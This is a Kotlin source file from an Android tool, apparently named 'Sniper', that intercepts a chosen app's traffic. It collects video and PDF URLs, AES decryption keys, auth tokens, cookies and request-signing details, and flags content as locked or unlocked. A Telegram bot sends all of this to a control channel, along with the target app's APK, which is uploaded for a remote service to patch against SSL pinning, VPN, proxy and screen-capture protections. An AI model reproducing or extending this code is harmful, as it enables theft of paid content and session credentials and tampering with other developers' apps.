package com.sniper.bubble

import android.content.Context
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.MultipartBody
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.CopyOnWriteArrayList
import java.util.concurrent.TimeUnit
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

data class CapturedItem(
    val folder: String,
    val title: String,
    val url: String,
    val kind: String,
    val headers: Map<String, String> = emptyMap(),
    val itemId: String = "",
    val ts: Long = System.currentTimeMillis()
)

data class LockedCandidate(
    val folder: String,
    val title: String,
    val thumbUrl: String,
    val itemId: String = ""
)

data class SignerBlueprint(
    val method: String,
    val url: String,
    val headers: Map<String, String>,
    val body: String
)

object CapturedStore {
    val items = CopyOnWriteArrayList<CapturedItem>()
    val lockedCandidates = CopyOnWriteArrayList<LockedCandidate>()
    val aesKeys = ConcurrentHashMap<String, String>()
    val latestHeaders = ConcurrentHashMap<String, String>()
    val pinnedBypassHosts = ConcurrentHashMap<String, Long>()
    private val seenUrls = LinkedHashSet<String>()
    private val seenThumbs = LinkedHashSet<String>()

    @Volatile var signerBlueprint: SignerBlueprint? = null
    @Volatile var demoStreamUrl: String = ""
    @Volatile var currentFolderHint: String = "General"
    @Volatile var selectedPkg: String = ""
    @Volatile var selectedAppName: String = ""
    @Volatile var autoPushEnabled: Boolean = false
    @Volatile var clientLockBypassEnabled: Boolean = true
    @Volatile var vpnActive: Boolean = false
    @Volatile var proxyActive: Boolean = false
    @Volatile var recorderActive: Boolean = false
    @Volatile var locksPatchedCount: Int = 0
    @Volatile var lastPinnedHost: String = ""

    var onUpdate: (() -> Unit)? = null

    fun markPinnedHost(host: String) {
        val h = host.lowercase().trim()
        if (h.isBlank()) return
        pinnedBypassHosts[h] = System.currentTimeMillis()
        lastPinnedHost = h
        onUpdate?.invoke()
    }

    fun isPinnedBypassed(host: String): Boolean {
        val h = host.lowercase().trim()
        return pinnedBypassHosts.containsKey(h)
    }

    fun clearPinnedHosts() {
        pinnedBypassHosts.clear()
        lastPinnedHost = ""
        onUpdate?.invoke()
    }

    @Synchronized
    fun addItem(
        title: String,
        url: String,
        kind: String,
        headers: Map<String, String> = emptyMap(),
        folder: String = "",
        itemId: String = ""
    ): Boolean {
        val clean = url.trim()
        if (clean.isEmpty() || !clean.startsWith("http")) return false
        val dedupeKey = clean.substringBefore("?").lowercase()
        if (seenUrls.contains(clean) || (kind == "video" && seenUrls.contains(dedupeKey))) return false

        seenUrls.add(clean)
        if (kind == "video") {
            seenUrls.add(dedupeKey)
            if (clean.contains(".m3u8", true) && demoStreamUrl.isBlank()) {
                demoStreamUrl = clean
            }
        }

        val resolvedFolder = folder.ifBlank { currentFolderHint.ifBlank { "General" } }.take(45)
        items.add(
            CapturedItem(
                folder = resolvedFolder,
                title = title.ifBlank { "Item #${items.size + 1}" }.take(90),
                url = clean,
                kind = kind,
                headers = headers,
                itemId = itemId
            )
        )
        onUpdate?.invoke()
        return true
    }

    @Synchronized
    fun addLockedCandidate(folder: String, title: String, thumbUrl: String, itemId: String = "") {
        val cleanThumb = thumbUrl.trim()
        if (!cleanThumb.startsWith("http") || seenThumbs.contains(cleanThumb)) return
        seenThumbs.add(cleanThumb)
        lockedCandidates.add(
            LockedCandidate(
                folder = folder.ifBlank { currentFolderHint.ifBlank { "General" } }.take(45),
                title = title.ifBlank { "Locked #${lockedCandidates.size + 1}" }.take(90),
                thumbUrl = cleanThumb,
                itemId = itemId
            )
        )
        onUpdate?.invoke()
    }

    fun addAesKey(keyUrl: String, base64Key: String) {
        if (keyUrl.isNotBlank() && base64Key.isNotBlank()) {
            val prev = aesKeys.put(keyUrl, base64Key)
            if (prev != base64Key) onUpdate?.invoke()
        }
    }

    fun saveSignerBlueprint(method: String, url: String, hdrs: Map<String, String>, body: String) {
        val cleanHdrs = LinkedHashMap<String, String>()
        for ((k, v) in hdrs) {
            val kl = k.lowercase()
            if (kl !in listOf("host", "content-length", "accept-encoding", "connection", "proxy-connection")) {
                cleanHdrs[k] = v
            }
        }
        signerBlueprint = SignerBlueprint(method, url, cleanHdrs, body)
        onUpdate?.invoke()
    }

    fun updateAuthHeaders(hdrs: Map<String, String>): Boolean {
        var changed = false
        for ((k, v) in hdrs) {
            val kl = k.lowercase()
            if (kl in listOf(
                    "authorization", "x-access-token", "cookie", "x-auth-token",
                    "api-version", "device-id", "token", "org-id", "x-org-id", "user-agent"
                ) && v.isNotBlank()
            ) {
                if (latestHeaders[k] != v) {
                    latestHeaders[k] = v
                    changed = true
                }
            }
        }
        if (changed) onUpdate?.invoke()
        return changed
    }

    @Synchronized
    fun clear() {
        items.clear()
        lockedCandidates.clear()
        seenUrls.clear()
        seenThumbs.clear()
        locksPatchedCount = 0
        onUpdate?.invoke()
    }
}

object TelegramPusher {
    private val http = OkHttpClient.Builder()
        .connectTimeout(25, TimeUnit.SECONDS)
        .readTimeout(60, TimeUnit.SECONDS)
        .writeTimeout(90, TimeUnit.SECONDS)
        .build()

    private const val PREF_NAME = "sniper_ultra_v4_cfg"
    private const val OFFLINE_KEY = "offline_queue_json"

    fun getConfig(ctx: Context): Triple<String, String, String> {
        val p = ctx.getSharedPreferences(PREF_NAME, Context.MODE_PRIVATE)
        return Triple(
            (p.getString("bot_token", "") ?: "").trim(),
            (p.getString("control_id", "") ?: "").trim(),
            (p.getString("target_id", "") ?: "").trim()
        )
    }

    fun saveConfig(ctx: Context, botToken: String, controlId: String, targetId: String) {
        ctx.getSharedPreferences(PREF_NAME, Context.MODE_PRIVATE).edit()
            .putString("bot_token", botToken.trim())
            .putString("control_id", controlId.trim())
            .putString("target_id", targetId.trim())
            .apply()
    }

    fun saveSelectedApp(ctx: Context, pkg: String, name: String) {
        CapturedStore.selectedPkg = pkg
        CapturedStore.selectedAppName = name
        CapturedStore.clearPinnedHosts()
        ctx.getSharedPreferences(PREF_NAME, Context.MODE_PRIVATE).edit()
            .putString("target_pkg", pkg)
            .putString("target_app_name", name)
            .apply()
    }

    fun loadSelectedApp(ctx: Context): Pair<String, String> {
        val p = ctx.getSharedPreferences(PREF_NAME, Context.MODE_PRIVATE)
        val pkg = p.getString("target_pkg", "") ?: ""
        val name = p.getString("target_app_name", "") ?: ""
        CapturedStore.selectedPkg = pkg
        CapturedStore.selectedAppName = name
        return pkg to name
    }

    fun buildJobJson(ctx: Context, selectedItems: List<CapturedItem>): JSONObject {
        val (_, _, targetId) = getConfig(ctx)
        val videos = JSONArray()
        val pdfs = JSONArray()
        val apis = JSONArray()

        selectedItems.forEachIndexed { idx, it ->
            val labeledTitle = if (it.folder != "General" && !it.title.startsWith("[")) {
                "[${it.folder}] ${it.title}"
            } else {
                it.title
            }
            val obj = JSONObject()
                .put("order", idx + 1)
                .put("folder", it.folder)
                .put("title", labeledTitle)
                .put("url", it.url)
                .put("id", it.itemId.ifBlank { "${it.url.hashCode()}" })
            when (it.kind) {
                "pdf" -> pdfs.put(obj)
                "api" -> apis.put(obj)
                else -> videos.put(obj)
            }
        }

        val lockedArr = JSONArray()
        CapturedStore.lockedCandidates.forEach { lc ->
            lockedArr.put(
                JSONObject()
                    .put("folder", lc.folder)
                    .put("title", lc.title)
                    .put("thumb_url", lc.thumbUrl)
                    .put("id", lc.itemId)
            )
        }

        val hdrObj = JSONObject()
        CapturedStore.latestHeaders.forEach { (k, v) -> hdrObj.put(k, v) }

        val keyObj = JSONObject()
        CapturedStore.aesKeys.forEach { (k, v) -> keyObj.put(k, v) }

        val bpObj = JSONObject()
        CapturedStore.signerBlueprint?.let { bp ->
            val bh = JSONObject()
            bp.headers.forEach { (k, v) -> bh.put(k, v) }
            bpObj.put("method", bp.method)
                .put("url", bp.url)
                .put("headers", bh)
                .put("body", bp.body)
        }

        return JSONObject()
            .put("type", "SNIPER_JOB")
            .put("version", "5.0")
            .put("source_app", CapturedStore.selectedAppName.ifBlank { "AndroidApp" })
            .put("created_at", System.currentTimeMillis())
            .put("target_channel", targetId)
            .put("demo_stream_url", CapturedStore.demoStreamUrl)
            .put("headers", hdrObj)
            .put("aes_keys", keyObj)
            .put("signer_blueprint", bpObj)
            .put("videos", videos)
            .put("pdfs", pdfs)
            .put("apis", apis)
            .put("locked_candidates", lockedArr)
    }

    fun pushJobToControlChannel(ctx: Context, jobJson: JSONObject): Pair<Boolean, String> {
        val (botToken, controlId, _) = getConfig(ctx)
        if (botToken.isBlank() || controlId.isBlank()) {
            return false to "Pehle BOT_TOKEN aur CONTROL_CHANNEL_ID save karein!"
        }
        val fileName = "sniper_v5_${System.currentTimeMillis() / 1000}.json"
        val jsonBytes = jobJson.toString(2).toByteArray(Charsets.UTF_8)
        val vCount = jobJson.optJSONArray("videos")?.length() ?: 0
        val pCount = jobJson.optJSONArray("pdfs")?.length() ?: 0
        val kCount = jobJson.optJSONObject("aes_keys")?.length() ?: 0
        val lCount = jobJson.optJSONArray("locked_candidates")?.length() ?: 0
        val appLabel = jobJson.optString("source_app", "App")
        val caption = "#SNIPER_JOB\nApp: $appLabel\nVid: $vCount | PDF: $pCount | AES Keys: $kCount | Locked: $lCount"

        return sendBytesDocument(botToken, controlId, fileName, jsonBytes, "application/json", caption).let { (ok, msg) ->
            if (ok) {
                flushOfflineQueue(ctx)
                true to "Tele Sync OK! (Vid:$vCount, PDF:$pCount, Keys:$kCount)"
            } else {
                saveOffline(ctx, jobJson)
                false to "Offline queue mein save kiya ($msg)"
            }
        }
    }

    fun pushTokenUpdate(ctx: Context): Boolean {
        val (botToken, controlId, _) = getConfig(ctx)
        if (botToken.isBlank() || controlId.isBlank() || CapturedStore.latestHeaders.isEmpty()) return false

        val hdrObj = JSONObject()
        CapturedStore.latestHeaders.forEach { (k, v) -> hdrObj.put(k, v) }
        val payload = JSONObject().put("type", "TOKEN_UPDATE").put("ts", System.currentTimeMillis()).put("headers", hdrObj)
        val body = JSONObject().put("chat_id", controlId).put("text", "#TOKEN_UPDATE\n$payload")
            .toString().toRequestBody("application/json".toMediaType())

        val req = Request.Builder().url("https://api.telegram.org/bot$botToken/sendMessage").post(body).build()
        return try {
            http.newCall(req).execute().use { it.isSuccessful }
        } catch (_: Exception) {
            false
        }
    }

    fun pushApkForCloudUnpin(ctx: Context, pkg: String, onProgress: (String) -> Unit): Pair<Boolean, String> {
        val (botToken, controlId, _) = getConfig(ctx)
        if (botToken.isBlank() || controlId.isBlank()) {
            return false to "Pehle Telegram Bot Token aur Control Channel ID save karein!"
        }
        val ai = try {
            ctx.packageManager.getApplicationInfo(pkg, 0)
        } catch (e: Exception) {
            return false to "App info nahi mili: ${e.message}"
        }

        val splits = ai.splitSourceDirs?.filter { File(it).exists() } ?: emptyList()
        val tempFile: File
        val outFileName: String
        var deleteTempAfter = false

        if (splits.isNotEmpty()) {
            onProgress("Split APKs bundle (.apks) ban raha hai (${splits.size + 1} files)...")
            outFileName = "${pkg}.apks"
            tempFile = File(ctx.cacheDir, outFileName)
            deleteTempAfter = true
            ZipOutputStream(FileOutputStream(tempFile)).use { zos ->
                val allApks = listOf(File(ai.sourceDir)) + splits.map { File(it) }
                allApks.forEach { apkFile ->
                    zos.putNextEntry(ZipEntry(apkFile.name))
                    FileInputStream(apkFile).use { it.copyTo(zos) }
                    zos.closeEntry()
                }
            }
        } else {
            tempFile = File(ai.sourceDir)
            outFileName = "${pkg}.apk"
        }

        val chunkSize = 20 * 1024 * 1024 // Low-RAM safe 20 MB chunk
        val totalSize = tempFile.length()
        val totalChunks = ((totalSize + chunkSize - 1) / chunkSize).toInt().coerceAtLeast(1)
        val jobId = "apk_${System.currentTimeMillis() / 1000}"

        return try {
            FileInputStream(tempFile).use { fis ->
                val buf = ByteArray(chunkSize)
                for (part in 1..totalChunks) {
                    onProgress("Uploading part $part/$totalChunks (${totalSize / (1024 * 1024)} MB total)...")
                    var readTotal = 0
                    while (readTotal < chunkSize) {
                        val n = fis.read(buf, readTotal, chunkSize - readTotal)
                        if (n <= 0) break
                        readTotal += n
                    }
                    val slice = if (readTotal == buf.size) buf else buf.copyOf(readTotal)
                    val caption = "#UNPIN_PART $jobId $part/$totalChunks $outFileName"
                    val (ok, err) = sendBytesDocument(
                        botToken, controlId, "${outFileName}.part$part", slice,
                        "application/octet-stream", caption
                    )
                    if (!ok) return false to "Part $part upload fail: $err"
                }
            }
            true to "Sent to Cloud Factory v5! 1-2 min mein SSL+VPN+Proxy+Blackscreen Patched APK Telegram par aa jayegi."
        } catch (e: Exception) {
            false to "Cloud Unpin error: ${e.message}"
        } finally {
            if (deleteTempAfter) tempFile.delete()
        }
    }

    fun pushRecordedVideo(ctx: Context, mp4File: File, title: String): Pair<Boolean, String> {
        val (botToken, controlId, targetId) = getConfig(ctx)
        val destChat = targetId.ifBlank { controlId }
        if (botToken.isBlank() || destChat.isBlank()) return false to "Telegram config empty!"
        if (!mp4File.exists() || mp4File.length() < 1000) return false to "Recorded file empty!"

        val sizeMb = mp4File.length() / (1024 * 1024)
        if (sizeMb > 48) {
            return true to "Saved locally (${sizeMb} MB): ${mp4File.absolutePath}"
        }
        val bytes = mp4File.readBytes()
        return sendBytesDocument(botToken, destChat, mp4File.name, bytes, "video/mp4", "Ghost Recording: $title")
    }

    private fun sendBytesDocument(
        botToken: String,
        chatId: String,
        fileName: String,
        bytes: ByteArray,
        mime: String,
        caption: String
    ): Pair<Boolean, String> {
        val body = MultipartBody.Builder()
            .setType(MultipartBody.FORM)
            .addFormDataPart("chat_id", chatId)
            .addFormDataPart("caption", caption)
            .addFormDataPart("document", fileName, bytes.toRequestBody(mime.toMediaType()))
            .build()

        val req = Request.Builder()
            .url("https://api.telegram.org/bot$botToken/sendDocument")
            .post(body)
            .build()

        return try {
            http.newCall(req).execute().use { resp ->
                if (resp.isSuccessful) true to "OK" else false to "HTTP ${resp.code}"
            }
        } catch (e: Exception) {
            false to (e.message?.take(45) ?: "Net error")
        }
    }

    private fun saveOffline(ctx: Context, job: JSONObject) {
        val p = ctx.getSharedPreferences(PREF_NAME, Context.MODE_PRIVATE)
        val arr = try { JSONArray(p.getString(OFFLINE_KEY, "[]")) } catch (_: Exception) { JSONArray() }
        arr.put(job)
        p.edit().putString(OFFLINE_KEY, arr.toString()).apply()
    }

    fun flushOfflineQueue(ctx: Context) {
        val p = ctx.getSharedPreferences(PREF_NAME, Context.MODE_PRIVATE)
        val arr = try { JSONArray(p.getString(OFFLINE_KEY, "[]")) } catch (_: Exception) { return }
        if (arr.length() == 0) return
        p.edit().putString(OFFLINE_KEY, "[]").apply()
        for (i in 0 until arr.length()) {
            val obj = arr.optJSONObject(i) ?: continue
            pushJobToControlChannel(ctx, obj)
        }
    }
}
